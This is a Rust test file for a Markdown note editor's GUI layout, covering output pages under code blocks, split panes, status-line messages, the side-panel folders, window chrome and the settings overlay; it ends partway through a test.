    /// What a block showed, with a page of it, under the block that ends on
    /// a line.
    fn paged(after: usize, text: &str) -> [Output; 1] {
        [Output {
            after,
            text: text.to_owned(),
            pictures: Vec::new(),
            page: Some(("assets/run-1.html".to_owned(), 1)),
        }]
    }

    #[test]
    fn a_page_of_output_has_a_room_under_its_block_and_the_layout_says_where() {
        let mut fonts = fonts();
        let mut editor = editor_with("```python\ntable\n```\nafter\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = paged(2, "a table");
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);

        // Under the block: what it printed, and then the room of its page.
        assert_eq!(ui.pane.extras, [3, 4]);
        assert_eq!(ui.pane.lines[3].text, "a table");
        assert_eq!(ui.pane.pages, [(4, "assets/run-1.html".to_owned(), 1)]);
        assert_eq!(ui.pane.lines[5].text, "after");
        // What shows pages is told of the note, of the page, and of where
        // its room is: in the only pane, which has the keys.
        let frame = ui.pages().clone();
        assert_eq!(frame.notes, ["a.md"]);
        let page = ("a.md".to_owned(), "assets/run-1.html".to_owned());
        assert_eq!(frame.pages, [page]);
        assert!(!frame.covered && frame.floats.is_empty());
        assert_eq!(frame.scale, 1.0);
        let [place] = frame.places.as_slice() else {
            panic!("not one room: {frame:?}")
        };
        assert_eq!(
            (place.note.as_str(), place.page.as_str(), place.run),
            ("a.md", "assets/run-1.html", 1)
        );
        assert_eq!((place.pane, place.keys, place.scrolls), (0, true, false));
        // The room is as wide as a block of code is drawn, and a few lines
        // tall until the page has said how tall it is.
        let tall = |place: &web::Place| place.room[3] - place.room[1];
        assert_eq!(place.room[0], ui.pane.body_left - 10.0);
        assert_eq!(place.room[2], ui.pane.body_left + ui.pane.text_width + 10.0);
        assert_eq!(tall(place), 4.0 * ui.line_px());
        assert_eq!(place.clip, ui.body_clip());
        // It is below what was printed, and the line after is below it.
        let row = |ui: &Ui, row: usize| {
            let mut runs = ui.pane.body.layout_runs();
            let run = runs.find(|run| run.line_i == row).unwrap();
            let top = ui.text_top() + run.line_top;
            (top, top + run.line_height)
        };
        assert!(row(&ui, 3).1 <= place.room[1] && place.room[3] <= row(&ui, 5).0);
        // All of it is in view, so that is where the page's view goes.
        assert!(web::seen(place).is_some_and(|at| at.whole));
        // And the room is marked: it is what is seen of a page that is
        // out of sight, or not there yet.
        let marks = |ui: &Ui, place: &web::Place| {
            let quads = ui.quads.iter();
            let at = |quad: &&Quad| {
                quad.color == ui.theme.code_background
                    && (quad.x, quad.y) == (place.room[0], place.room[1])
                    && quad.h == place.room[3] - place.room[1]
            };
            quads.filter(at).count()
        };
        assert_eq!(marks(&ui, place), 1);

        // The page says how tall it is: its room is that tall.
        assert!(ui.set_page_height("assets/run-1.html", 0, 206.0));
        assert!(!ui.set_page_height("assets/run-1.html", 0, 206.0));
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        let place = &ui.pages().places[0];
        assert_eq!((tall(place), place.scrolls), (206.0, false));
        // One taller than most of the pane has six tenths of the pane, and
        // scrolls in that.
        ui.set_page_height("assets/run-1.html", 0, 5000.0);
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        let place = &ui.pages().places[0];
        assert_eq!(tall(place), (ui.body_height * 0.6).round());
        assert!(place.scrolls);

        // With a menu up, the room is where it was, and it is said that
        // the note is covered.
        let room = place.room;
        let menu = Overlay::Menu(Menu::new());
        let mut under = View {
            overlay: &menu,
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut under);
        assert!(ui.pages().covered);
        assert_eq!(ui.pages().places[0].room, room);

        // Without a page, what a block printed is all there is under it.
        let plain = [Output {
            page: None,
            ..outputs[0].clone()
        }];
        let mut shown = View {
            outputs: &plain,
            outputs_version: 2,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        assert_eq!(ui.pane.extras, [3]);
        assert!(ui.pane.pages.is_empty() && ui.pages().places.is_empty());
        assert!(ui.pages().pages.is_empty());
    }

    #[test]
    fn the_room_of_a_page_moves_with_the_note_and_is_cut_at_the_top_of_its_pane() {
        let mut fonts = fonts();
        let lines: String = (1..=60).map(|n| format!("line {n}\n")).collect();
        let mut editor = editor_with(&format!("```python\ntable\n```\n{lines}"));
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = paged(2, "");
        ui.set_page_height("assets/run-1.html", 0, 200.0);
        let mut turn = |ui: &mut Ui, lines: isize| {
            let mut shown = View {
                outputs: &outputs,
                outputs_version: 1,
                ..view(&mut editor, &mut top, true)
            };
            ui.scroll_lines(&mut fonts, &mut shown, lines);
        };
        turn(&mut ui, 0);
        let before = ui.pages().places[0].room;
        assert_eq!(before[3] - before[1], 200.0);

        // The wheel moves the note by two lines: the room goes with it,
        // to the pixel.
        turn(&mut ui, 2);
        let after = ui.pages().places[0].room;
        assert_eq!(before[1] - after[1], 2.0 * ui.line_px());
        assert_eq!(before[3] - after[3], 2.0 * ui.line_px());
        // Further, and its top is above the pane: the view of the page is
        // what is left of the room, with that much cut off its top.
        turn(&mut ui, 5);
        let place = &ui.pages().places[0];
        assert!(place.room[1] < place.clip[1] && place.room[3] > place.clip[1]);
        let at = web::seen(place).expect("some of it is in view");
        assert_eq!(at.y as f32, place.clip[1]);
        assert_eq!(at.cut, place.clip[1] - place.room[1].round());
        assert_eq!(at.height as f32, place.room[3].round() - place.clip[1]);
        assert!(!at.whole);
        // Past it altogether, there is no room laid out; but the page is
        // still one of the note's, to be come back to.
        turn(&mut ui, 20);
        assert!(ui.pages().places.is_empty());
        assert_eq!(ui.pages().pages.len(), 1);
        turn(&mut ui, -40);
        assert_eq!(ui.pages().places[0].room, before);
    }

    #[test]
    fn a_page_in_a_note_that_both_panes_show_has_a_room_in_each() {
        let mut fonts = fonts();
        let mut one = editor_with("```python\ntable\n```\nafter\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1201, 500, 1.0);
        let outputs = paged(2, "");
        let mut aside = one.aside();
        for left in [false, true] {
            let shown = View {
                outputs: &outputs,
                outputs_version: 1,
                ..view(&mut one, &mut top, true)
            };
            let mut split = beside(
                shown,
                (0, "a.md"),
                Beside::Same(&mut aside),
                &mut other_top,
                left,
            );
            if let Some(other) = split.other.as_mut() {
                (other.outputs, other.outputs_version) = (&outputs, 1);
            }
            ui.layout(&mut fonts, &mut split);
            // The other pane is laid out first; the one with the keys is
            // on the side the workspace says.
            let places = &ui.pages().places;
            let [theirs, mine] = places.as_slice() else {
                panic!("not two rooms: {places:?}")
            };
            assert!(mine.keys && !theirs.keys);
            assert_eq!(
                (mine.pane, theirs.pane),
                (usize::from(left), usize::from(!left))
            );
            // Each room is in its own pane's stretch of the window.
            for place in [theirs, mine] {
                assert!(place.clip[0] <= place.room[0] && place.room[2] <= place.clip[2]);
                assert!(web::seen(place).is_some());
            }
            let (left_pane, right_pane) = match left {
                true => (theirs, mine),
                false => (mine, theirs),
            };
            assert!(left_pane.clip[2] < right_pane.clip[0]);
        }
        // A page says how tall it is in the pane it is in: the same page
        // in the other pane, at another width, may be another height.
        ui.set_page_height("assets/run-1.html", 1, 200.0);
        let shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut one, &mut top, true)
        };
        let mut split = beside(
            shown,
            (0, "a.md"),
            Beside::Same(&mut aside),
            &mut other_top,
            true,
        );
        if let Some(other) = split.other.as_mut() {
            (other.outputs, other.outputs_version) = (&outputs, 1);
        }
        ui.layout(&mut fonts, &mut split);
        let tall = |pane: usize| {
            let mut places = ui.pages().places.iter();
            let place = places.find(|place| place.pane == pane).unwrap();
            place.room[3] - place.room[1]
        };
        assert_eq!((tall(0), tall(1)), (4.0 * ui.line_px(), 200.0));
    }

    #[test]
    fn what_floats_over_the_note_is_said_so_that_no_page_is_shown_under_it() {
        let mut fonts = fonts();
        let mut editor = editor_with("so $x = \\s\n```python\n```\nafter\n");
        editor.feed("A");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = paged(2, "");
        let completion = Completion {
            items: folio_app::assist::commands("s"),
            selected: 0,
            line: 0,
            start: 8,
        };
        assert!(completion.items.len() > 4, "enough to reach the page");
        let open = ["a.md".to_owned()];
        let mut typing = View {
            completion: Some(&completion),
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut typing);
        // The list is under the line being typed, and so over the room of
        // the page: no view is wanted there while it is.
        assert!(!ui.pages().floats.is_empty());
        assert_eq!(ui.pages().places.len(), 1);
        assert_eq!(web::plan(&[], ui.pages(), &open, web::MOST), []);
        // With nothing floating, one is.
        let mut plain = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut plain);
        assert!(ui.pages().floats.is_empty());
        let steps = web::plan(&[], ui.pages(), &open, web::MOST);
        assert!(
            matches!(steps[..], [web::Step::Make { place: 0, .. }]),
            "{steps:?}"
        );
    }

    #[test]
    fn the_status_line_says_when_a_page_of_output_has_the_keys() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        let mut shown = View {
            in_output: true,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        assert!(ui.status_left.lines[0].text().contains("OUTPUT"));
        // The note has no cursor meanwhile: what is typed does not go there.
        assert!(ui.typing_at().is_none());
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.status_left.lines[0].text().contains("NORMAL"));
        assert!(ui.typing_at().is_some());
    }

    #[test]
    fn what_is_wrong_is_marked_where_it_is_and_said_where_the_cursor_is() {
        let mut fonts = fonts();
        let text = "```python\nprint(undefined)\nfor x in y\n```\n\nsee $x^$ here\n";
        let mut editor = editor_with(text);
        editor.feed("j");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let marks = |ui: &Ui, color: Rgba| -> Vec<(f32, f32, f32)> {
            let quads = ui.quads.iter().filter(|quad| quad.color == color);
            quads.map(|quad| (quad.x, quad.y, quad.w)).collect()
        };
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(marks(&ui, ui.theme.warning).is_empty());
        // (Math that cannot be typeset is marked whether or not anything
        // was found in the code.)
        let broken = marks(&ui, ui.theme.error);
        assert_eq!(broken.len(), 1, "the math that cannot be typeset");
        let math_row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 5)
            .unwrap();
        assert!(broken[0].1 > ui.body_top + math_row.line_top);

        let problems = [
            Problem {
                line: 1,
                columns: 6..15,
                message: "'undefined' is not defined anywhere in this note".to_owned(),
                warning: true,
            },
            Problem {
                line: 2,
                columns: 9..10,
                message: "expected ':'".to_owned(),
                warning: false,
            },
        ];
        let mut checked = View {
            problems: &problems,
            problem: Some(problems[0].message.as_str()),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut checked);
        // Under the name, as wide as the name, in the colour of a warning;
        // and under the end of the line that will not run, in another.
        let cell = ADVANCE_EM * ui.font_px();
        let warned = marks(&ui, ui.theme.warning);
        assert_eq!(warned.len(), 1);
        assert!(
            (warned[0].0 - (ui.pane.body_left + 6.0 * cell)).abs() < 1.5,
            "{warned:?}"
        );
        assert!((warned[0].2 - 9.0 * cell).abs() < 1.5, "{warned:?}");
        let wrong = marks(&ui, ui.theme.error);
        assert_eq!(wrong.len(), 2);
        assert!(wrong[0].1 > warned[0].1, "a line further down");
        // What is wrong where the cursor is, is said on the status line.
        assert!(
            ui.status_left.lines[0]
                .text()
                .contains("is not defined anywhere"),
            "{}",
            ui.status_left.lines[0].text()
        );
        // Something the editor has to say comes first.
        editor.feed(":nosuchcommand<CR>");
        let said = editor.message().map(str::to_owned);
        let mut both = View {
            problems: &problems,
            problem: Some(problems[0].message.as_str()),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut both);
        if let Some(said) = said {
            assert!(ui.status_left.lines[0].text().contains(&said));
        }
    }

    #[test]
    fn folders_in_the_side_panel_open_out_and_close_up() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Note\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 1000, 600, 1.0);
        let note = |path: &str| folio_core::NoteSummary {
            id: folio_core::DocId::generate(),
            path: folio_core::NotePath::parse(path).unwrap(),
            title: None,
            labels: Vec::new(),
        };
        let mut panel = Panel::default();
        panel.folders = ["ideas", "work", "work/old"].map(str::to_owned).to_vec();
        panel.notes = vec![
            note("a.md"),
            note("ideas/later.md"),
            note("work/old/done.md"),
            note("work/plan.md"),
        ];
        let listed = |ui: &Ui| -> Vec<String> {
            let rows = ui
                .side
                .lines
                .iter()
                .map(|line| line.text().trim_end().to_owned());
            let from = rows
                .clone()
                .position(|row| row.starts_with("ALL NOTES"))
                .unwrap();
            rows.skip(from + 1).collect()
        };
        let mut beside = View {
            panel: Some(&panel),
            path: "work/plan.md",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut beside);
        // Folders first, each with what is in it under it; then the notes
        // that are in no folder.
        assert_eq!(
            listed(&ui),
            [
                " \u{25be} ideas",
                "   later",
                " \u{25be} work",
                "   \u{25be} old",
                "     done",
                "   plan",
                " a"
            ]
        );
        let rope = editor.rope().clone();
        let folder = find(&ui, &rope, &Target::Folder("work".to_owned()));
        assert!(
            folder.is_some_and(|at| at.0 < ui.side_width),
            "a folder can be clicked"
        );
        assert!(find(&ui, &rope, &Target::Note("work/old/done.md".to_owned())).is_some());

        // Closed up, a folder says how much is in it and shows none of it.
        panel.folded = vec!["work".to_owned()];
        let mut closed = View {
            panel: Some(&panel),
            path: "work/plan.md",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut closed);
        assert_eq!(
            listed(&ui),
            [" \u{25be} ideas", "   later", " \u{25b8} work  2", " a"]
        );
        assert!(find(&ui, &rope, &Target::Note("work/plan.md".to_owned())).is_none());
        assert!(find(&ui, &rope, &Target::Folder("work".to_owned())).is_some());
    }

    #[test]
    fn line_numbers_are_sized_with_the_text() {
        let mut fonts = fonts();
        let mut editor = editor_with("one\ntwo\nthree\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        let mut size = |ui: &mut Ui, font_size: f32| {
            let mut numbered = View {
                numbers: Numbers::On,
                font_size,
                ..view(&mut editor, &mut top, true)
            };
            ui.layout_complete(&mut fonts, &mut numbered);
            let number = ui.pane.gutter[0].0.metrics().font_size;
            (
                number,
                ui.pane.body_left,
                ui.pane.gutter[1].2 - ui.pane.gutter[0].2,
            )
        };
        let (small, left, apart) = size(&mut ui, 15.0);
        let (large, left_large, apart_large) = size(&mut ui, 30.0);
        // (At the sizes nearest those at which a character is a whole
        // number of pixels wide: text set between pixels looks soft.)
        let cell = |size: f32| size * ADVANCE_EM;
        assert!((cell(small) - 8.0).abs() < 0.01, "{small}");
        assert!((cell(large) - 16.0).abs() < 0.01, "twice the text: {large}");
        assert!(apart_large > apart * 1.8, "and each beside its own line");
        assert!(left_large >= left, "with room made for them");
        // Each number sits on the baseline of the line it numbers.
        let run = ui.pane.body.layout_runs().next().unwrap();
        let (_, _, down) = &ui.pane.gutter[0];
        assert!(*down >= run.line_top - 1.0 && *down < run.line_top + run.line_height);
    }

    #[test]
    fn text_is_set_on_whole_pixels_and_numbers_stay_in_line() {
        let mut fonts = fonts();
        // Lines with something on them, and lines with nothing.
        let mut editor = editor_with("one\n\nthree\n\n\nsix\n");
        let mut top = 0;
        for (scale, font_size) in [(1.0, 15.0), (1.25, 15.0), (1.5, 13.0), (1.0, 18.0)] {
            let mut ui = window(&mut fonts, 900, 500, scale);
            let mut numbered = View {
                numbers: Numbers::On,
                font_size,
                ..view(&mut editor, &mut top, false)
            };
            ui.layout_complete(&mut fonts, &mut numbered);
            let at = format!("at {scale}x, size {font_size}");

            // Every letter of the note starts on a whole pixel, as does
            // every letter of the status line: neither is soft.
            let whole = |buffer: &Buffer| {
                let mut glyphs = buffer.layout_runs().flat_map(|run| run.glyphs.iter());
                glyphs.all(|glyph| glyph.x.fract() == 0.0 && glyph.w.fract() == 0.0)
            };
            assert!(whole(&ui.pane.body), "the note, {at}");
            assert!(
                whole(&ui.status_left) && whole(&ui.status_right),
                "the status, {at}"
            );

            // The numbers are a line apart, every one: a line with nothing
            // on it has its number where a line of text has its.
            let downs: Vec<f32> = ui.pane.gutter.iter().map(|(_, _, down)| *down).collect();
            assert_eq!(downs.len(), 6, "{at}");
            let apart: Vec<f32> = downs.windows(2).map(|pair| pair[1] - pair[0]).collect();
            assert!(
                apart.iter().all(|gap| (gap - ui.line_px()).abs() <= 1.0),
                "{at}: {apart:?}, a line being {}",
                ui.line_px()
            );
        }
    }

    #[test]
    fn the_window_has_a_bar_of_its_own_with_its_buttons() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        // Where the system draws the frame, one note needs no bar.
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.tab_bar_height, 0.0);
        let rope = editor.rope().clone();
        assert_eq!(
            ui.hit(450.0, 4.0, &rope)
                .filter(|t| matches!(t, Target::Window(_))),
            None
        );

        // Where the window draws it, the bar is always there: the tabs at
        // one end of it, the window's buttons at the other.
        ui.set_chrome(Some(Chrome::default()));
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let bar = ui.tab_bar_height;
        assert!(bar >= 30.0 && ui.body_top > bar);
        let button = |ui: &Ui, wanted: Frame| {
            let found = ui
                .window_targets
                .iter()
                .find(|(_, target)| *target == Target::Window(wanted));
            found.map(|(rect, _)| *rect).expect("the window's button")
        };
        let (close, larger, away) = (
            button(&ui, Frame::Close),
            button(&ui, Frame::Maximize),
            button(&ui, Frame::Minimize),
        );
        assert_eq!(close[2], 900.0, "the close button is in the corner");
        assert!(
            away[2] <= larger[0] && larger[2] <= close[0],
            "in the usual order"
        );
        assert_eq!((close[1], close[3]), (0.0, bar));
        let middle = |rect: Rect| ((rect[0] + rect[2]) / 2.0, (rect[1] + rect[3]) / 2.0);
        let (x, y) = middle(close);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::Window(Frame::Close)));
        // Each has its mark, and the tab is still a tab.
        assert_eq!(ui.chrome_images.len(), 4, "and the gear of the settings");
        let tab = find(&ui, &rope, &Target::Tab(0)).expect("the note's tab");
        assert!(tab.0 < away[0]);
        // The rest of the bar is what the window is moved by.
        assert_eq!(
            ui.hit(450.0, bar / 2.0, &rope),
            Some(Target::Window(Frame::Drag))
        );
        assert_ne!(
            ui.hit(450.0, bar + 40.0, &rope),
            Some(Target::Window(Frame::Drag))
        );

        // As large as it can be, the middle button puts it back as it was:
        // another mark.
        let before = ui.chrome_images[1].picture.clone();
        ui.set_chrome(Some(Chrome {
            maximized: true,
            fullscreen: false,
        }));
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_ne!(ui.chrome_images[1].picture.rgba, before.rgba);
        // A mark is drawn in whole lines: the one for putting the window
        // away is one row of pixels, wholly opaque.
        let mark = frame_glyph(FrameGlyph::Minimize, 10, 1, Rgba::rgb(9, 9, 9));
        let opaque = mark.rgba.chunks(4).filter(|pixel| pixel[3] == 255).count();
        let faint = mark.rgba.chunks(4).filter(|pixel| pixel[3] > 0).count();
        assert_eq!((opaque, faint), (10, 10));

        // More tabs than fit move along, so that the one shown is in view
        // and none is under the window's buttons.
        let names: Vec<String> = (0..30).map(|at| format!("a long name {at}")).collect();
        let mut many = View {
            tabs: names,
            active: 29,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut many);
        let shown = ui
            .chrome_targets
            .iter()
            .find(|(_, target)| *target == Target::Tab(29));
        let (rect, _) = shown.expect("the tab that is shown");
        assert!(rect[0] >= 0.0 && rect[2] <= away[0], "{rect:?}");
        let (x, y) = middle(*rect);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::Tab(29)));
        let (x, y) = middle(away);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::Window(Frame::Minimize)));
    }

    #[test]
    fn the_settings_are_a_list_over_the_note_to_be_clicked() {
        use folio_app::page::{Row, Section, What};

        let row = |what, name, control| Row {
            what,
            name,
            about: "what it does",
            control,
        };
        let numbers = Control::Choice {
            options: vec!["Off", "On", "Relative"],
            chosen: 1,
        };
        let many = (0..30).map(|_| row(What::Spelling, "Spell check", Control::Switch(true)));
        let page = SettingsPage {
            vault: "notes".to_owned(),
            query: String::new(),
            sections: vec![
                Section {
                    title: "Appearance",
                    rows: vec![
                        row(What::Theme, "Theme", Control::Value("Nord".to_owned())),
                        row(What::FontSize, "Text size", Control::Number(15)),
                        row(What::Numbers, "Line numbers", numbers),
                        row(What::Rendered, "Rendered Markdown", Control::Switch(false)),
                    ],
                },
                Section {
                    title: "Writing",
                    rows: many.collect(),
                },
            ],
            selected: 0,
        };
        let overlay = Overlay::Settings(page.clone());
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        ui.set_chrome(Some(Chrome::default()));
        let rope = editor.rope().clone();
        let mut shown = View {
            overlay: &overlay,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);

        // A box over the note, as a list of notes is: within the window,
        // under the bar and over the status line, however many rows there
        // are to show.
        let status = ui.bar_height();
        let frame = ui.overlay_frame.expect("the list is up");
        assert!(frame[0] > 0.0 && frame[2] < 900.0, "{frame:?}");
        assert!(
            frame[1] > ui.tab_bar_height && frame[3] <= 500.0 - status,
            "{frame:?}"
        );
        // Every row of it that is in view can be clicked.
        let theme = find(&ui, &rope, &Target::Setting(0)).expect("the first row");
        assert!(find(&ui, &rope, &Target::Setting(3)).is_some());
        // What changes a row is at its right-hand end, in parts: back and
        // on for a value, down and up for a number, each of a choice.
        let part = |ui: &Ui, row: usize, part: usize| {
            let wanted = Target::SettingPart(row, part);
            let found = ui
                .overlay_targets
                .iter()
                .find(|(_, target)| *target == wanted);
            found
                .map(|(rect, _)| *rect)
                .expect("a part of the row's control")
        };
        let (back, on) = (part(&ui, 0, 0), part(&ui, 0, 1));
        assert!(theme.0 < back[0] && back[2] < on[0], "{back:?} {on:?}");
        assert!(on[2] <= frame[2], "inside the box");
        let (x, y) = ((on[0] + on[2]) / 2.0, (on[1] + on[3]) / 2.0);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::SettingPart(0, 1)));
        assert!(part(&ui, 1, 0)[0] < part(&ui, 1, 1)[0]);
        let options: Vec<Rect> = (0..3).map(|at| part(&ui, 2, at)).collect();
        assert!(options[0][2] <= options[1][0] && options[1][2] <= options[2][0]);
        // (A switch is its whole row.)
        assert!(
            !ui.overlay_targets
                .iter()
                .any(|(_, t)| *t == Target::SettingPart(3, 0))
        );
        // A switch is a track with a knob in it, both of them round.
        assert!(ui.overlay_rounds.len() >= 4, "{}", ui.overlay_rounds.len());

        // Between rows the box is still the box, and a click anywhere else
        // is a click away from it; the bar is still what moves the window.
        assert_eq!(
            ui.hit(frame[0] + 2.0, frame[1] + 2.0, &rope),
            Some(Target::Inside)
        );
        assert_eq!(ui.hit(4.0, 300.0, &rope), None);
        assert_eq!(ui.hit(450.0, 6.0, &rope), Some(Target::Window(Frame::Drag)));

        // A row that is out of sight is not there to click; choosing it
        // brings it into view, and what has gone out at the top with it
        // does not reach up out of the list.
        assert!(
            !ui.overlay_targets
                .iter()
                .any(|(_, t)| *t == Target::Setting(30))
        );
        let overlay = Overlay::Settings(SettingsPage {
            selected: 30,
            ..page.clone()
        });
        let mut shown = View {
            overlay: &overlay,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        assert!(ui.page_scroll > 0.0);
        let frame = ui.overlay_frame.expect("the list is up");
        let chosen = ui
            .overlay_targets
            .iter()
            .find(|(_, t)| *t == Target::Setting(30));
        let (rect, _) = chosen.expect("the row chosen is in view");
        assert!(
            rect[1] >= frame[1] && rect[3] <= frame[3],
            "{rect:?} in {frame:?}"
        );
        let rows = ui
            .overlay_targets
            .iter()
            .filter(|(_, t)| matches!(t, Target::Setting(_)));
        assert!(rows.clone().all(|(rect, _)| rect[1] > frame[1] + status));
        assert!(rows.count() < 31, "not all of them at once");

        // With nothing found there is still a box, which says so.
        let overlay = Overlay::Settings(SettingsPage {
            query: "zzz".to_owned(),
            sections: Vec::new(),
            selected: 0,
            ..page
        });
        let mut shown = View {
            overlay: &overlay,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        assert!(ui.overlay_frame.is_some());
        assert!(
            !ui.overlay_targets
                .iter()
                .any(|(_, t)| matches!(t, Target::Setting(_)))
        );
    }

    #[test]
    fn the_settings_have_a_gear_and_the_side_panels_buttons_keep_inside_it() {
        let mut fonts = fonts();
        let mut editor = editor();
        let rope = editor.rope().clone();
        let panel = Panel::default();
        let tool = |target: &Target| {
            let command = Command::NewNote;
            let _ = command;
            matches!(
                target,
                Target::Command(Command::NewNote | Command::ManageNotes | Command::Settings)
            )
        };
        for (width, height, scale) in [
            (1040, 760, 1.0),
            (1040, 760, 2.0),
            (1040, 760, 1.5),
            (460, 400, 1.0),
            (420, 300, 2.0),
        ] {
            let mut top = 0;
            let mut ui = window(&mut fonts, width, height, scale);
            let mut beside = View {
                panel: Some(&panel),
                ..view(&mut editor, &mut top, true)
            };
            ui.layout(&mut fonts, &mut beside);
            let side = ui.side_width;
            assert!(side > 0.0);
            // Whatever is in the row of buttons along its top is inside it.
            let tools: Vec<&(Rect, Target)> = (ui.chrome_targets.iter())
                .filter(|(rect, target)| tool(target) && rect[0] < side)
                .collect();
            assert!(!tools.is_empty(), "{width}x{height} at {scale}");
            for (rect, target) in &tools {
                assert!(
                    rect[0] >= 0.0 && rect[2] <= side,
                    "{target:?} at {rect:?} in a panel {side} wide ({width}x{height} at {scale})"
                );
            }
            // The gear at the end of the status line is the settings too,
            // beside the menu and not over it.
            let on_bar = |target: &Target| {
                let found = (ui.chrome_targets.iter()).find(|(rect, has)| {
                    has == target && rect[1] >= height as f32 - ui.bar_height()
                });
                found.map(|(rect, _)| *rect).expect("on the status line")
            };
            let gear = on_bar(&Target::Command(Command::Settings));
            let menu = on_bar(&Target::Menu);
            assert!(gear[2] <= menu[0] && gear[0] >= 0.0, "{gear:?} {menu:?}");
            let (x, y) = ((gear[0] + gear[2]) / 2.0, (gear[1] + gear[3]) / 2.0);
            assert_eq!(
                ui.hit(x, y, &rope),
                Some(Target::Command(Command::Settings))
            );
            // Each gear is a picture, drawn over its bar.
            let gears = ui.chrome_images.len();
            assert!(gears >= 1, "{gears}");
        }
        // At the usual size all three are there: two named, and a gear.
        let mut top = 0;
        let mut ui = window(&mut fonts, 1040, 760, 1.0);
        let mut beside = View {
            panel: Some(&panel),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut beside);
        let in_panel = |wanted: Command| {
            let found = (ui.chrome_targets.iter())
                .find(|(rect, has)| *has == Target::Command(wanted) && rect[2] <= ui.side_width);
            found.map(|(rect, _)| *rect)
        };
        let (new, notes, gear) = (
            in_panel(Command::NewNote).expect("New"),
            in_panel(Command::ManageNotes).expect("Notes"),
            in_panel(Command::Settings).expect("the gear"),
        );
        assert!(new[2] <= notes[0] && notes[2] <= gear[0]);
        assert_eq!(
            ui.chrome_images.len(),
            2,
            "one in the panel, one on the status line"
        );
        // The mark is a wheel: a hole in its middle, and teeth round it.
        let mark = frame_glyph(FrameGlyph::Gear, 16, 1, Rgba::rgb(9, 9, 9));
        let at = |x: u32, y: u32| mark.rgba[((y * 16 + x) * 4 + 3) as usize];
        assert_eq!(at(8, 8), 0, "the hole");
        assert_eq!(at(4, 8), 255, "the wheel");
        assert_eq!(at(0, 0), 0, "outside it");
    }

    #[test]
    fn the_wheel_goes_up_past_a_picture_the_cursor_is_on() {
        // A vault with one tall picture in it.
        let vault = std::env::temp_dir().join(format!("folio-gui-wheel-{}", std::process::id()));
        std::fs::create_dir_all(vault.join("assets")).unwrap();
        let file = std::fs::File::create(vault.join("assets/tall.png")).unwrap();
        let mut encoder = png::Encoder::new(file, 60, 220);
        encoder.set_color(png::ColorType::Rgba);
        encoder.set_depth(png::BitDepth::Eight);
        let mut writer = encoder.write_header().unwrap();
        writer
            .write_image_data(&[90u8, 160, 240, 255].repeat(60 * 220))
            .unwrap();
        writer.finish().unwrap();

        // A note with the picture in the middle of it, and the cursor on
        // the picture's line: the line is shown as written, with the
        // picture in a row of its own under it.
        let mut text = String::new();
        (0..40).for_each(|at| text.push_str(&format!("line {at}\n")));
        text.push_str("![tall](../assets/tall.png)\n");
        (0..40).for_each(|at| text.push_str(&format!("after {at}\n")));
        let mut fonts = fonts();
        let mut ui = Ui::new(
            &mut fonts,
            Renderer::new(Some(&vault), || {}),
            700,
            420,
            1.0,
        );
        let mut editor = editor_with(&text);
        editor.feed("41G");
        assert_eq!(editor.line_col().0, 40);
        let mut top = 0;
        let still = |editor: &mut Editor, top: &mut usize| -> (String, usize) {
            let _ = (&editor, &top);
            (String::new(), 0)
        };
        let _ = still;
        ui.layout_complete(
            &mut fonts,
            &mut View {
                smooth: false,
